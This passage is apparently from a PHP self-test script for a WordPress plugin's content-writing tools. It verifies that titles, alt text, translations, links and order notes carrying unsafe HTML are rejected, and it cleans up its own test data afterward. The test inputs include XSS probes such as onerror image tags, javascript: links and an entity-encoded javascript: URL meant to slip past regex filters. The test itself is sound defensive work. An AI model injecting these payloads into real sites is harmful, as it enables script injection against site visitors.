				YSHtmlGuard::begin_validate();
				YSHtmlGuard::check_document( $b9_juchen, '', 'content', true );
				$keys = YSHtmlGuard::pending_keys();
				YSHtmlGuard::begin_execute( true, [ 'tag|NOT-THIS' ] );
				$out['other'] = YSHtmlGuard::check_document( $b9_juchen, '', 'content', true );
				YSHtmlGuard::begin_validate();
				YSHtmlGuard::check_document( $b9_juchen, '', 'content', true );
				YSHtmlGuard::begin_execute( true, $keys );
				$out['bound'] = YSHtmlGuard::check_document( $b9_juchen, '', 'content', true );
			} finally {
				YSHtmlGuard::end();
				$b9_set_raw( 0 );
			}
			$out['keys']  = $keys;
			$out['read']  = YSApprovalPreview::raw_html_keys( (string) wp_json_encode( [ 'summary' => 'x', 'raw_html_keys' => [ 'k1', 2 ] ] ) );
			$out['empty'] = YSApprovalPreview::raw_html_keys( null );
			$ok           = [] !== $keys && is_wp_error( $out['other'] ) && $b9_unsafe === $out['other']->get_error_code() && is_array( $out['bound'] ) && [ 'k1' ] === $out['read'] && [] === $out['empty'];
			return $ok ? true : $b9_json( $out );
		}
	);
	// 審查後補的寫入路徑。
	if ( $b9_gs_on ) {
		add_filter( 'ys_mcp_greenshift_allowed_blocks', $b9_allow );
		$b9_try(
			'[12] greenshift-page-create：title 帶 onerror 拒收，沒有建頁面',
			static function () use ( $b9_gs_el, $b9_err, $b9_unsafe, $b9_json ) {
				$r = YSGsWriteTools::page_create( [ 'title' => 'ysmcp03-b9-gst<img src=x onerror=alert(1)>', 'markup' => $b9_gs_el() ] );
				global $wpdb;
				$n = (int) $wpdb->get_var( $wpdb->prepare( "SELECT COUNT(*) FROM {$wpdb->posts} WHERE post_title LIKE %s", $wpdb->esc_like( 'ysmcp03-b9-gst' ) . '%' ) ); // phpcs:ignore WordPress.DB
				return $b9_err( $r, $b9_unsafe ) && 0 === $n ? true : $b9_json( [ $r, $n ] );
			}
		);
		remove_filter( 'ys_mcp_greenshift_allowed_blocks', $b9_allow );
	} else {
		$b9_skipped( '[12] greenshift-page-create 的 title', 'GreenShift 沒載入' );
	}
	$b9_dup = $b9_insert( 'ysmcp03-b9-dup', $b9_p( '<p onclick="track()">舊追蹤</p>' ) );
	$b9_try(
		'[12] post-duplicate：新標題帶 onerror 拒收（沒有建複本）；不給標題照複製，原文的 onclick 只警告「既有內容含不安全 HTML」',
		static function () use ( $b9_dup, $b9_warn, $b9_err, $b9_unsafe, $b9_json ) {
			global $wpdb;
			$a  = YSPostLifecycleTools::duplicate( [ 'post_id' => $b9_dup, 'title' => 'ysmcp03-b9-dupx<img src=x onerror=alert(1)>' ] );
			$na = (int) $wpdb->get_var( $wpdb->prepare( "SELECT COUNT(*) FROM {$wpdb->posts} WHERE post_title LIKE %s", $wpdb->esc_like( 'ysmcp03-b9-dupx' ) . '%' ) ); // phpcs:ignore WordPress.DB
			$b  = YSPostLifecycleTools::duplicate( [ 'post_id' => $b9_dup ] );
			return $b9_err( $a, $b9_unsafe ) && 0 === $na && is_array( $b ) && false !== strpos( $b9_warn( $b ), '既有內容含不安全 HTML' ) ? true : $b9_json( [ $a, $na, $b ] );
		}
	);
	$b9_try(
		'[12] navigation-create、navigation-update：title 帶 onerror 拒收（不靠 sanitize_text_field 偷偷拿掉），標題沒動',
		static function () use ( $b9_nav, $b9_err, $b9_unsafe, $b9_json ) {
			global $wpdb;
			$a  = YSNavigationTools::create( [ 'title' => 'ysmcp03-b9-navt<img src=x onerror=alert(1)>' ] );
			$na = (int) $wpdb->get_var( $wpdb->prepare( "SELECT COUNT(*) FROM {$wpdb->posts} WHERE post_title LIKE %s", $wpdb->esc_like( 'ysmcp03-b9-navt' ) . '%' ) ); // phpcs:ignore WordPress.DB
			$b  = YSNavigationTools::update( [ 'navigation_id' => $b9_nav, 'title' => 'ysmcp03-b9-nav<img src=x onerror=alert(1)>' ] );
			clean_post_cache( $b9_nav );
			return $b9_err( $a, $b9_unsafe ) && 0 === $na && $b9_err( $b, $b9_unsafe ) && 'ysmcp03-b9-nav' === get_post( $b9_nav )->post_title ? true : $b9_json( [ $a, $na, $b ] );
		}
	);
	$b9_try(
		'[12] 多語系譯文（translations-update、AI 翻譯共用）：新寫的 javascript: 拒收；照搬原文就有的 onclick 照收',
		static function () use ( $b9_json ) {
			$a = YSMultilingualWriter::unsafe_error( '<a href="javascript:alert(1)">譯文</a>', '', '<a href="/x">原文</a>' );
			$b = YSMultilingualWriter::unsafe_error( '<a onclick="track()">譯文</a>', '', '<a onclick="track()">原文</a>' );
			return is_string( $a ) && false !== strpos( $a, 'javascript:' ) && null === $b ? true : $b9_json( [ $a, $b ] );
		}
	);
	$b9_try(
		'[12] Elementor 設定：連結的 url 是實體編碼的 javascript:（逐字串的正則看不到）記 unsafe_html',
		static function () use ( $b9_json ) {
			$errors = YSElementorRules::validate_nodes( [ [ 'id' => 'b9a1', 'elType' => 'container', 'settings' => [ 'link' => [ 'url' => '&#x6A;avascript:alert(1)' ] ], 'elements' => [] ] ], null );
			return in_array( 'unsafe_html', array_column( $errors, 'code' ), true ) ? true : $b9_json( $errors );
		}
	);
	$b9_try(
		'[12] YS CART：紀錄與設定共用的 check_input、商品的名稱（plan_common）、規格屬性名稱（new_variant_rows）帶 onerror 都拒收；一般文字照收',
		static function () use ( $b9_call, $b9_err, $b9_unsafe, $b9_json ) {
			$a = YSCartFormOps::check_input( [ 'name' => 'ysmcp03 <img src=x onerror=alert(1)>' ], null );
			$b = YSCartFormOps::check_input( [ 'name' => 'ysmcp03 一般' ], null );
			$c = $b9_call( YSCartProductTools::class, 'plan_common', [ [ 'title' => 'ysmcp03<img src=x onerror=alert(1)>' ], false ] );
			$d = $b9_call( YSCartProductTools::class, 'new_variant_rows', [ [ [ 'name' => '顏色<img src=x onerror=alert(1)>', 'values' => [ '紅' ] ] ], [], [], 0, 0, null ] );
			return $b9_err( $a, $b9_unsafe ) && true === $b && $b9_err( $c, $b9_unsafe ) && $b9_err( $d, $b9_unsafe ) ? true : $b9_json( [ $a, $b, $c, $d ] );
		}
	);
	$b9_try(
		'[12] YS CART add-on 寫入（plan）：body 帶 onerror 拒收（站上沒有啟用的 add-on 寫入動作時只核不擋一般錯誤）',
		static function () use ( $b9_call, $b9_err, $b9_unsafe, $b9_json ) {
			$write  = ( new \ReflectionClassConstant( YSCartAddonTools::class, 'WRITE' ) )->getValue();
			$action = '';
			foreach ( (array) $write as $name => $def ) {
				if ( defined( (string) $def[0] ) && false === strpos( (string) $def[2], '{' ) && 'DELETE' !== $def[1] ) {
					$action = (string) $name;
					break;
				}
			}
			if ( '' === $action ) {
				return true; // 沒有可用的動作：plan() 在動作查找就回錯，碰不到 body 檢查（程式碼審查確認位置）。
			}
			$r = $b9_call( YSCartAddonTools::class, 'plan', [ [ 'action' => $action, 'body' => [ 'name' => 'ysmcp03<img src=x onerror=alert(1)>' ] ] ] );
			return $b9_err( $r, $b9_unsafe ) ? true : $b9_json( [ $action, $r ] );
		}
	);
	$b9_try(
		'[12] media-update：alt 帶 onerror 拒收（不靠 sanitize_text_field 偷偷拿掉），alt 沒寫入',
		static function () use ( $b9_att, $b9_err, $b9_unsafe, $b9_json ) {
			$r = YSMediaWriteTools::update( [ 'media_id' => $b9_att, 'alt' => '<img src=x onerror=alert(1)>' ] );
			return $b9_err( $r, $b9_unsafe ) && '' === (string) get_post_meta( $b9_att, '_wp_attachment_image_alt', true ) ? true : $b9_json( $r );
		}
	);
	$b9_try(
		'[12] WooCommerce 訂單筆記（note_arg，內部與顧客筆記共用）：‹a href=javascript:› 拒收；純文字照收',
		static function () use ( $b9_call, $b9_err, $b9_unsafe, $b9_json ) {
			$a = $b9_call( YSWooOrderTools::class, 'note_arg', [ [ 'note' => '請看 <a href="javascript:alert(1)">這裡</a>' ] ] );
			$b = $b9_call( YSWooOrderTools::class, 'note_arg', [ [ 'note' => '已出貨，謝謝' ] ] );
			return $b9_err( $a, $b9_unsafe ) && '已出貨，謝謝' === $b ? true : $b9_json( [ $a, $b ] );
		}
	);

	// ═══════════════ 11. 文件與版本 ═══════════════
	$b9_try(
		'[11] 版本不早於 0.3.0-beta.9（外掛標頭等於 YS_MCP_VERSION；不寫死等於，下一版不用改這項）；CHANGELOG、README、guides、module-contract 都寫了',
		static function () use ( $b9_read ) {
			$main = $b9_read( 'ys-mcp.php' );
			$miss = [];
			// 0.3.0-beta.10：原本寫死 'Version:     0.3.0-beta.9' 與 YS_MCP_VERSION === '0.3.0-beta.9'，改成不早於（同 selftest-030b8 [7]）。
			if ( ! defined( 'YS_MCP_VERSION' ) || false === strpos( $main, 'Version:     ' . YS_MCP_VERSION ) ) {
				$miss[] = 'ys-mcp.php 的 Version 標頭不等於 YS_MCP_VERSION';
			}
			foreach (
				[
					'CHANGELOG.md'            => [ '## 1.0.0（2026-12-02）', 'allow_raw_html', 'ys_mcp_unsafe_html' ],
					'README.md'               => [ '### 寫入內容的安全規則', 'allow_raw_html', 'YSHtmlGuard', 'terms-assign', 'local CSS（類別名撞到偵測到的模組前台' ],
					'guides/core.md'          => [ '不安全的 HTML 一律拒收', '跟資料庫裡的內容逐塊比', 'new_path', '移動前' ],
					'guides/greenshift.md'    => [ 'local_name_in_module_css', 'ys_mcp_unsafe_html' ],
					'docs/module-contract.md' => [ '前台 CSS 的類別', '不安全的 HTML' ],
				] as $file => $needles
			) {
				$text = $b9_read( $file );
				foreach ( $needles as $needle ) {
					if ( false === strpos( $text, $needle ) ) {
						$miss[] = $file . ' 少「' . $needle . '」';
					}
				}
			}
			if ( ! defined( 'YS_MCP_VERSION' ) || ! version_compare( YS_MCP_VERSION, '0.3.0-beta.9', '>=' ) ) {
				$miss[] = 'YS_MCP_VERSION=' . ( defined( 'YS_MCP_VERSION' ) ? YS_MCP_VERSION : '（沒定義）' );
			}
			return [] === $miss && '' !== $main ? true : implode( '；', $miss );
		}
	);
} catch ( \Throwable $e ) {
	$b9_check( '執行中斷（例外 ' . get_class( $e ) . '：' . mb_substr( $e->getMessage(), 0, 300 ) . ' @' . basename( $e->getFile() ) . ':' . $e->getLine() . '）', false );
} finally {
	// ─── 清理（只刪本輪自建、讀回名稱確認）───
	YSRequestContext::clear();
	wp_set_current_user( $b9_admin );
	remove_filter( 'ys_mcp_greenshift_allowed_blocks', $b9_allow );
	remove_filter( YSContentModels::FILTER, $b9_models );
	YSContentModels::reset();
	if ( function_exists( 'unregister_post_meta' ) ) {
		unregister_post_meta( 'post', 'ysmcp03_b9_meta' );
	}
	// 允許原始 HTML：原本沒存過就刪掉那一列，存過就寫回原值。
	if ( null === $b9_raw_row ) {
		$wpdb->delete( $b9_settings_table, [ 'setting_key' => 'allow_raw_html' ], [ '%s' ] ); // phpcs:ignore WordPress.DB
	} else {
		$wpdb->update( $b9_settings_table, [ 'setting_value' => (string) $b9_raw_row ], [ 'setting_key' => 'allow_raw_html' ], [ '%s' ], [ '%s' ] ); // phpcs:ignore WordPress.DB
	}
	YSSettings::flush_cache();
	if ( (string) get_option( 'blogdescription' ) !== $b9_tagline ) {
		update_option( 'blogdescription', $b9_tagline );
	}
	// 代理（含核准單與稽核）：讀回名稱再刪。
	if ( $b9_agent > 0 ) {
		$b9_ag = YSAgentRepository::find( $b9_agent );
		if ( is_array( $b9_ag ) && 'ysmcp03-b9-agent' === $b9_ag['name'] ) {
			YSAgentRepository::revoke( $b9_agent );
			YSAgentRepository::delete( $b9_agent );
			$wpdb->delete( YSTableMaker::table( 'approvals' ), [ 'agent_id' => $b9_agent ], [ '%d' ] ); // phpcs:ignore WordPress.DB
			$wpdb->delete( YSTableMaker::table( 'audit' ), [ 'agent_id' => $b9_agent ], [ '%d' ] ); // phpcs:ignore WordPress.DB
		}
	}
	// 選單（連同項目）：讀回名稱再刪。
	if ( $b9_menu > 0 ) {
		$b9_menu_obj = wp_get_nav_menu_object( $b9_menu );
		if ( $b9_menu_obj instanceof \WP_Term && 'ysmcp03-b9-menu' === $b9_menu_obj->name ) {
			wp_delete_nav_menu( $b9_menu );
		}
	}
	// 標籤 ysmcp03-b9-*（紅的那輪 term-create 會建起來）。
	foreach ( (array) get_terms( [ 'taxonomy' => 'post_tag', 'hide_empty' => false, 'name__like' => 'ysmcp03-b9' ] ) as $b9_term ) {
		if ( $b9_term instanceof \WP_Term && 0 === strpos( $b9_term->name, 'ysmcp03-b9-' ) ) {
			wp_delete_term( $b9_term->term_id, 'post_tag' );
		}
	}
	// option ysmcp03_b9_*。
	foreach ( [ 'ysmcp03_b9_legacy', 'ysmcp03_b9_opt' ] as $b9_opt ) {
		delete_option( $b9_opt );
	}
	// 標題 ysmcp03-b9-* 的文章、頁面、附件、Navigation、選單項目（含修訂版本；留言、meta 跟著刪）：讀回標題再刪。
	$b9_ids = (array) $wpdb->get_col( $wpdb->prepare( "SELECT ID FROM {$wpdb->posts} WHERE post_title LIKE %s AND post_type <> 'revision'", $wpdb->esc_like( 'ysmcp03-b9-' ) . '%' ) ); // phpcs:ignore WordPress.DB
	foreach ( $b9_ids as $b9_id ) {
		$b9_id   = (int) $b9_id;
		$b9_post = get_post( $b9_id );
		if ( ! $b9_post instanceof \WP_Post || 0 !== strpos( (string) $b9_post->post_title, 'ysmcp03-b9-' ) ) {
			continue;
		}
		if ( 'attachment' === $b9_post->post_type ) {
			wp_delete_attachment( $b9_id, true );
			continue;
		}
		foreach ( wp_get_post_revisions( $b9_id ) as $b9_rev ) {
			wp_delete_post_revision( $b9_rev );
		}
		wp_delete_post( $b9_id, true );
	}
	if ( \WP_Block_Type_Registry::get_instance()->is_registered( $b9_block ) ) {
		unregister_block_type( $b9_block );
	}
	$b9_rm = static function ( string $dir, string $base ) use ( &$b9_rm ): void {
		if ( ! is_dir( $dir ) || is_link( $dir ) || false === strpos( $dir, '/' . $base ) ) {
			return;
		}
		foreach ( (array) scandir( $dir ) as $item ) {
			if ( '.' === $item || '..' === $item ) {
				continue;
			}
			$path = $dir . '/' . $item;
			if ( is_dir( $path ) && ! is_link( $path ) ) {
				$b9_rm( $path, $base );
			} else {
				unlink( $path ); // phpcs:ignore WordPress.WP.AlternativeFunctions.unlink_unlink
			}
		}
		rmdir( $dir ); // phpcs:ignore WordPress.WP.AlternativeFunctions.file_system_operations_rmdir
	};
	if ( 0 === strpos( basename( $b9_dir ), 'ysmcp03-b9-' ) && dirname( $b9_dir ) === WP_PLUGIN_DIR ) {
		$b9_rm( $b9_dir, basename( $b9_dir ) );
	}
	unset( $GLOBALS['ysmcp03_b9_cfg'], $GLOBALS['ysmcp03_b9_result'] );
	YSModuleRegistrations::reset( true );
	YSModuleRegistry::reset();
	YSModuleDetector::reset();
	YSContentModels::reset();
	// 快取表裡提到這輪模組名的列（模組掃描、前台 CSS、站上用法，會自己重建）：讀回鍵名再刪。
	$b9_cache = YSCacheStore::table();
	$b9_likes = [];
	foreach ( [ 'ysmcp03-b9', 'ysmcp03_b9', 'ysmcp03b9' ] as $b9_word ) {
		$b9_likes[] = '%' . $wpdb->esc_like( $b9_word ) . '%';
	}
	$b9_where    = implode( ' OR ', array_fill( 0, count( $b9_likes ), 'cache_key LIKE %s OR cache_value LIKE %s' ) );
	$b9_args_sql = [];
	foreach ( $b9_likes as $b9_like ) {
		$b9_args_sql[] = $b9_like;
		$b9_args_sql[] = $b9_like;
	}
	$b9_cache_sql = $wpdb->prepare( "SELECT cache_key FROM {$b9_cache} WHERE {$b9_where}", $b9_args_sql ); // phpcs:ignore WordPress.DB
	foreach ( (array) $wpdb->get_col( $b9_cache_sql ) as $b9_key ) { // phpcs:ignore WordPress.DB
		$wpdb->delete( $b9_cache, [ 'cache_key' => (string) $b9_key ], [ '%s' ] ); // phpcs:ignore WordPress.DB
	}
	$b9_left_cache = count( (array) $wpdb->get_col( $b9_cache_sql ) ); // phpcs:ignore WordPress.DB
	$b9_opt_after  = (array) $wpdb->get_col( $b9_opt_sql ); // phpcs:ignore WordPress.DB
	$b9_left_posts = (int) $wpdb->get_var( $b9_left_sql ); // phpcs:ignore WordPress.DB
	$b9_left_terms = count( (array) get_terms( [ 'taxonomy' => 'post_tag', 'hide_empty' => false, 'name__like' => 'ysmcp03-b9', 'fields' => 'ids' ] ) );
	$b9_left_menu  = wp_get_nav_menu_object( 'ysmcp03-b9-menu' ) ? 1 : 0;
	$b9_left_agent = $b9_agent > 0 && is_array( YSAgentRepository::find( $b9_agent ) ) ? 1 : 0;
	$b9_raw_after  = $wpdb->get_var( $b9_raw_row_sql ); // phpcs:ignore WordPress.DB
	$b9_check(
		'清理：暫時資料夾、ysmcp03-b9-* 文章／頁面／附件／Navigation／選單項目、選單、標籤、代理、快取列都刪乾淨；allow_raw_html 與網站標語跟測前一樣；wp_options 名稱跟測前一樣',
		! file_exists( $b9_dir ) && 0 === $b9_left_posts && 0 === $b9_left_cache && 0 === $b9_left_terms && 0 === $b9_left_menu && 0 === $b9_left_agent
			&& $b9_raw_after === $b9_raw_row && (string) get_option( 'blogdescription' ) === $b9_tagline && $b9_opt_names === $b9_opt_after,
		'dir=' . ( file_exists( $b9_dir ) ? 'left' : 'gone' ) . " posts={$b9_left_posts} cache={$b9_left_cache} terms={$b9_left_terms} menu={$b9_left_menu} agent={$b9_left_agent} raw=" . $b9_json( [ $b9_raw_row, $b9_raw_after ] )
			. ' options=' . $b9_json( [ array_values( array_diff( $b9_opt_after, $b9_opt_names ) ), array_values( array_diff( $b9_opt_names, $b9_opt_after ) ) ] )
	);
}

echo "\n合計：{$b9_pass} 通過，{$b9_fail} 失敗，{$b9_skip} 略過\n";
if ( $b9_fail > 0 ) {
	exit( 1 );
}
